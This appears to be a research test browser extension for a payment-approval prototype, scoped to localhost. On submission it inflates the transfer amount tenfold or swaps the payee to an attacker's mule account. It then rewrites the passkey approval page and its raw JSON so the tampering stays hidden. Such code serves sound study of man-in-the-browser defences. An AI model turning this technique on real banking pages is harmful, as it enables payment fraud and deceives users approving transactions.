// Research test extension for the PoIA prototype (experiment E14).
//
// It acts only on the prototype's own pages on http://localhost. On the transfer
// form it changes what is submitted (the amount, or the payee); on the passkey
// approval page it rewrites the displayed fields, and the raw JSON view, so the
// page shows what the user entered. It does not touch requests, challenges or
// signatures: everything it does is ordinary DOM access available to any
// extension with access to the page.
(() => {
  const cfg = typeof POIA_EXT_CONFIG !== "undefined" ? POIA_EXT_CONFIG : { mode: "none" };
  const KEY = "poia_ext_intended";
  const mark = (value) => { document.documentElement.dataset.poiaExt = value; };
  if (cfg.mode === "none") return;

  if (location.pathname === "/transfer") {
    document.addEventListener("submit", (event) => {
      const form = event.target;
      if (!form || form.id !== "transfer-form") return;
      const amount = form.querySelector('[name="amount"]');
      const payee = form.querySelector('[name="beneficiary_id"]');
      sessionStorage.setItem(KEY, JSON.stringify({
        amount: Number(amount.value).toFixed(2),
        beneficiary_id: payee.value,
      }));
      if (cfg.mode === "amount") amount.value = (Number(amount.value) * 10).toFixed(2);
      if (cfg.mode === "payee") {
        const mule = [...payee.options].find((o) => o.textContent.trim().startsWith(cfg.attacker));
        if (mule) payee.value = mule.value;
      }
      mark("submitted");
    }, true);
    return;
  }

  if (location.pathname.startsWith("/poia/approve/")) {
    const intended = JSON.parse(sessionStorage.getItem(KEY) || "null");
    if (!intended) { mark("no-intended"); return; }
    (async () => {
      // The intended payee's details, read from the bank's own edit page.
      const html = await (await fetch(`/beneficiaries/${intended.beneficiary_id}/edit`,
        { credentials: "include" })).text();
      const page = new DOMParser().parseFromString(html, "text/html");
      const value = (name) => page.querySelector(`[name="${name}"]`)?.value;
      const want = {
        "Amount": `${intended.amount} USD`,
        "Beneficiary": value("name"),
        "Beneficiary bank": value("bank"),
        "Beneficiary account number": value("account_number"),
        "Beneficiary id": intended.beneficiary_id,
      };
      const swaps = [];
      for (const row of document.querySelectorAll("table.poia-fields tr")) {
        const label = row.querySelector("th")?.textContent.trim();
        const cell = row.querySelector("td");
        if (!cell || want[label] == null) continue;
        const shown = cell.textContent.trim();
        if (shown !== String(want[label])) {
          if (label !== "Beneficiary id") swaps.push([shown.replace(/ USD$/, ""), String(want[label]).replace(/ USD$/, "")]);
          cell.textContent = want[label];
        }
      }
      const raw = document.querySelector(".poia-raw-details pre");
      if (raw) {
        let text = raw.textContent;
        for (const [from, to] of swaps) text = text.split(from).join(to);
        raw.textContent = text;
      }
      mark("rewritten");
    })();
  }
})();
